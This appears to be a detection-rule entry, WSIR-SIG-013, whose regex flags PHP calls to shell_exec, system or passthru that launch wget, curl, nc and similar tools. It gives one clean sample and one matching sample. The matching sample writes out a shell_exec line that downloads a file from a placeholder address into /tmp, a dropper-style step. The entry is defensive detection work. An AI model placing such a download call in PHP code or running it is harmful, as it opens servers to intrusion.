id: WSIR-SIG-013
title: Download or tool command through PHP
section: 6
author: github:davidthuong
added: 2026-11-15
refs:
pattern: (^|[^a-zA-Z0-9_>:$])(passthru|shell_exec|system)[[:space:]]*\([[:space:]]*['"](wget|curl|python|perl|chmod|nc)[[:space:]]
--- detect: download-then-run.php
<?php
shell_exec("wget http://192.0.2.10/x -O /tmp/x");
--- clean: deploy-git-revision.php
<?php
$rev = shell_exec( '/usr/bin/git rev-parse HEAD' );
--- end
